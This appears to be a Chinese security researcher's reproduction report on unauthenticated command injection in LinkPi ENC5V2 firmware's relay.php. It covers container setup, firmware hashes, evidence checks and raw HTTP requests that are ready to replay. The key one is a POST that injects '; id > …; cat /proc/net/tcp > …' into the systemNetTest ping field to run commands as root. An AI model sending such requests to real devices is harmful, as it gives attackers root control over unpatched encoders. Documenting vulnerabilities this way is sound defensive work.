# VULN-relay-ctx-cmdinj-multi —— LinkPi ENC5V2 20260930 `relay.php` 多方法未认证命令注入（每个方法独立 sink：`systemNetTest` 等）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5V2（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`）
- 组件：`/link/webflex/link/relay.php` + `link/ctx/system.php`、`link/ctx/conf.php` 等（与 ENC1 字节一致）
- 根因：
  - `relay.php` 未鉴权即派发 `Link\Api\<class>::<func>`。
  - 同一下派发器下多个方法各自把请求字段拼进 `exec()`：代表 sink `System::systemNetTest` → `exec('ping '.$param.' -c1 -W 1', $output)`（system.php:86/88）；另有 `Conf::updateTimezoneConf`（`exec("cp .../zoneinfo/".$area."/".$city." /etc/localtime")`）、`Conf::setFlipValue`（`exec("fw_setenv flip ".$flip)`）、`System::formatDisk`、`System::tailscale` 等。
- 触发：未认证 `POST /link/relay.php` `class=system` `func=systemNetTest`，`data=127.0.0.1 -c1 -W 1; id > /link/config/net_<x>.txt; ...`。
- 可观察现象（实测）：
  - `systemNetTest` 返回含 ping 输出的 `data` 数组；`GET /config/net_b5e93e8a.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`（86 帧，sha256 `3d690435abf84102a0663052f591df832c5f8b85bc211e26a79af870d8674e83`）、`poc/VULN-relay-ctx-cmdinj-multi.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 口径：与 `VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-saveconfigfile-filewrite-rce` 相同——同一个未认证入口（relay.php，CVE-2026-155911 入口）下，每个方法各自是一个独立 sink（不同函数、不同 exec 调用点、不同入参字段）。按协调者要求合并为 1 条条目；除特别注明外均在容器内实测（`POST /link/relay.php` 注入 `id > /link/config/<probe>` → `GET /config/<probe>` 200 `uid=0(root)`）。
- 完整同类方法表见同源 ENC1 报告 §2（注意 ENC1 的表格列出大量 `Conf`/`System` 方法；ENC5V2 的 webflex 与该报告所用的 199 版本在方法面上与 ENC1 字节一致，本轮只重测了代表 sink）。
- 需要的运行状态：仅 nginx + php-fpm（镜像已起），无需 daemon/重启。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc5v2-20260930.zip`（192,652,310 字节，与 HTTP Content-Length 一致，
  来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc5v2-20260930.zip`）
  - zip sha256：`e3703a0de0e150d22e1f1ac64a58b4048c213b1401d0deb85817ef6a3b57772e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4261，392,816,600 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`0c950ae791054c721e85e395462d7b95e98814c62c10efb5f7f889eb5282e290`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`42cc5c55b5ada6c5f6b4f858c859d5cb1fbb618e5d8a7ed5c9201582858b9da7`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib64` 下 glibc 2.29；`/link/bin/NetManager`、`/link/bin/Monitor` 为 aarch64 ELF，
    not stripped），在 linux/arm64 容器里原生运行（仅 UPX 加壳的 nginx/php-fpm 走 qemu-user）。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCSHV2 / ENC4(HI3531DV200) 20260930 **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：`/link/shell` 与 ENCSHV2 20260930 只差 `cron.sh`（`ntpd` 参数 `-qNnd` 与开机
    `reboot` 段不同）与 `init/chip.sh`（芯片初始化）；`/usr/nginx/conf`、`/usr/php/etc` 逐字节一致；本固件另有 `link/shell/*.swp`。
  - 芯片/机型：`hardware.json` `fac=ENC5V2`、`model=ENC5V2`、`chip=SS528V100`、`interfaceV` 5 路 HDMI
    （`HDMI-1`..`HDMI-5`），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.mux=bspmm 0x010FF0048 0x0`、
    `gpio.index=201`；启用了 `portCtrl=false`、`button=false`，`function.ndi/srt/hls/intercom/remote=true`。
  - `/link/bin/Monitor` 存在且 `app.sh mk_mon_monitor()` 对 `SS528V100` 会返回 `sleep 3 && /link/bin/Monitor`
    （排除列表只有 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610）；nginx `/RPC6` → 127.0.0.1:7020。
- **镜像**：`linkpi-enc5v2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；`/link/bin/*` 等 aarch64 glibc 二进制原生运行；
    厂商 `usr/nginx/sbin/nginx` 与 `usr/php/sbin/php-fpm` 是 **UPX 3.94 加壳**的 aarch64 静态 ELF，
    在本机（Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，故用 `/qemu-aarch64-static`
    运行（与 ENC4 HI3531DV200 机型同一处理）；nginx 原路径放 3 行 shim 让 PHP 里的 in-guest exec 也走 qemu；
    厂商二进制本身未改。`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `$QEMU /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 / ENCSHV2 20260930 的差异**（迁移对照用）：
  1. 芯片 **SigmaStar SS528V100**（ENC1 为 HI3520DV400、ENCSHV2 为 SS524V100），本次为首个该芯片的 LinkPi 机型；
     二进制为 **aarch64**（/lib64 glibc 2.29），vendor daemon 为 SS528V100 对应构建（sha256 与友商机型不同）；
  2. `/link/webflex` 全部 PHP 与 ENC1 / ENCSHV2 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 存在：`RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象未登记，实测 `gpio.getState`
     → 502 且 daemon SIGSEGV），`JsonRPCServer::call` 空指针解引用路径仍在（符号 @ 0x33e60，解引用点 0x3405c）；
  5. `hardware.json` `gpio.type=sysfs`；5 路 HDMI 输入（非 SDI 机型）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5v2_20260930 linkpi-enc5v2:20260930
PORT=$(docker port linkpi_enc5v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-ctx-cmdinj-multi.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-ctx-cmdinj-multi \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/net_b5e93e8a.txt` | 404 | 153 |
| 38 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/net_b5e93e8a.txt` | 200 | 51 |
| 63 | `GET /config/net_src_590e0771.txt` | 200 | 2550 |
| 79 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3d7f1ca6ca3aad6ef71c2282
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=040a6ab25dcb17ae605f308db7adf484; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/net_<hex>.txt` → 404

```http
GET /config/net_b5e93e8a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3d7f1ca6ca3aad6ef71c2282
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/systemNetTest`，`data` 拼 `; id > …; cat /proc/net/tcp > …; #`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 155
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3d7f1ca6ca3aad6ef71c2282
Connection: close

{"url": "system/systemNetTest", "data": "127.0.0.1 -c1 -W 1; id > /link/config/net_b5e93e8a.txt; cat /proc/net/tcp > /link/config/net_src_590e0771.txt; #"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=1f8fe8deb7762285fbf147b399268210; path=/

{
    "data": [
        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",
        "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.023 ms",
        "",
        "--- 127.0.0.1 ping statistics ---",
        "1 packets transmitted, 1 packets received, 0% packet loss",
        "round-trip min\/avg\/max = 0.023\/0.023\/0.023 ms"
  …
```

### 第 4 步：读回：`GET /config/net_<hex>.txt` → `uid=0(root)`

```http
GET /config/net_b5e93e8a.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3d7f1ca6ca3aad6ef71c2282
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：`GET /config/net_src_<hex>.txt`

```http
GET /config/net_src_590e0771.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3d7f1ca6ca3aad6ef71c2282
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 050011AC:0050 0141A8C0:F1AF 01 00000000:00000000 00:00000000 00000000     0        0 454445076 2 000000005ddd4e17 20 4 31 10 -1
   9: 0100007F:2328 0100007F:A94C 01 00000000:00000008 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-ctx-cmdinj-multi.pcap`：**86 帧**；sha256 `3d690435abf84102a0663052f591df832c5f8b85bc211e26a79af870d8674e83`
- nonce：`RV-3d7f1ca6ca3aad6ef71c2282`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57795`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/net_b5e93e8a.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php system/systemNetTest (data='127.0.0.1 -c1 -W 1; id > /link/config/net_b5e93e8a.txt; cat /proc/net/'): HTTP 200 body[:100]='{\n    "data": [\n        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",\n        "64 bytes from 127.0.0.'` |
| PASS | `verify: GET /config/net_b5e93e8a.txt -> uid=0(root) (exec('ping '.$param.' -c1 -W 1')): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.5', 80, '192.168.65.1', 61871), ('172.17.0.5', 80, '192.168.65.1', 40984)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 表内每个同类方法未在 ENC5V2 上逐条重跑（ENS 代码一致，复用 ENC1 的逐条实测记录）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
